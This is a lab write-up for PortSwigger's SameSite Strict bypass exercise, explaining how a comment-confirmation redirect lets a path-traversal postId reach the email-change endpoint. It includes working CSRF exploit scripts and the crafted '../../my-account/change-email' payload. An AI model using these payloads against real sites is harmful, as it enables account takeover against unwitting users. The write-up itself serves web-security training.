---
title: "SameSite Strict Bypass via Client-Side Redirect | PortSwigger"
description: >-
  SameSite Strict Bypass via Client-Side Redirect notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: repeat
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# SameSite Strict Bypass via Client-Side Redirect

### SameSite Strict Bypass via Client-side Redirect

{% embed URL="https://portswigger.net/web-security/CSRF/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-client-side-redirect" %}

The  change email  form of the lab is vulnerable to the CSRF. The aim is to change the victim's email address by hosting the exploit on the supplied exploit server.

**Test access**/
Account used in the lab: `wiener:peter`

### Observations Principales

1. The e-mail change feature works via a GET request of this type:

```
/my-account/change-email?email=test@test.com&submit=1
```

<figure><img src="../../.gitbook/assets/{F725B8E6-39FA-4AB5-B021-83E05A2866ED}.png" alt=""><figcaption></figcaption></figure>

By sending a JavaScript redirect like this:

```javascript
<script>
location="https://0a75004904ecc7828082cb3b00cc0068.web-security-academy.net/my-account/change-email?email=hack@test.com&submit=1";
</script>
```

* the page asks to authenticate if the user is not logged in — the query does not take the session cookie when it comes from another site.

<figure><img src="../../.gitbook/assets/{40D344CB-B245-47BB-978B-67395A966759}.png" alt="" width="563"><figcaption></figcaption></figure>

The `Set-Cookie` header contains `SameSite=Strict`, which prevents the sending of the session cookie when browsing initiated from another context (cross-site), normally blocking classic redirection attacks.

<figure><img src="../../.gitbook/assets/{40E7CE84-9F58-4CE0-ABBA-C36450709733}.png" alt=""><figcaption></figcaption></figure>

### Area Exploited (comments → Confirmation → Redirection)

1. There is a comment area that then redirects to:

<figure><img src="../../.gitbook/assets/{5A780B31-5971-4D76-905D-3D15A05DA61D}.png" alt="" width="563"><figcaption></figcaption></figure>

```
post/comment/confirmation?postId=8
```

<figure><img src="../../.gitbook/assets/{F8EFB3C0-8422-4F58-A261-EA208AEDD2FE}.png" alt=""><figcaption></figcaption></figure>

A script on the confirmation page extracts the `postId` parameter and redirects after 3 seconds to the corresponding post:

```javascript
redirectOnConfirmation = (blogPath) => {
    setTimeout(() => {
        const url = new URL(window.location);
        const postId = url.searchParams.get("postId");
        window.location = blogPath + '/' + postId;
    }, 3000);
}
```

<figure><img src="../../.gitbook/assets/{FF4DA673-40BE-4323-A16B-79A11BAD3B25}.png" alt="" width="353"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{BA448886-F21F-4DC4-AFE8-B2E111BBA46C}.png" alt=""><figcaption></figcaption></figure>

```javascript
window.location = blogPath + '/' + postId;
```

```
window.location = blogPath + '/' + ../my-account;
```

Observing this behavior, we note that `postId` is not strictly obliged: if one changes its value (e.g. `test`), the redirection is to `.../test` without apparent validation.

#### Surrounding the SameSite Strict via Manipulated Path

Idea: Replace redirection to `blogPath + '/' + postId` with `postId` containing relative `..` segments to reach a path from the target site (back-directory), for example:

`/post/comment/confirmation?postId=../my-account`

* the redirect then leads to a higher directory without blocking the session cookie.

<figure><img src="../../.gitbook/assets/{F1ABC765-E66E-4261-BE0B-43E5E79F14C6}.png" alt="" width="563"><figcaption></figcaption></figure>

By building a more specific `postId`, we directly target the change function of the email:

```
/post/comment/confirmation?postId=../../my-account/change-email?email=hack@jordann.com%26submit=1
```

Simple redirect to the e-mail change page:

```javascript
<script>
location="https://0a75004904ecc7828082cb3b00cc0068.web-security-academy.net/post/comment/confirmation?postId=../../my-account/change-email?email=hack@jordann.com%26submit=1";
</script>
```
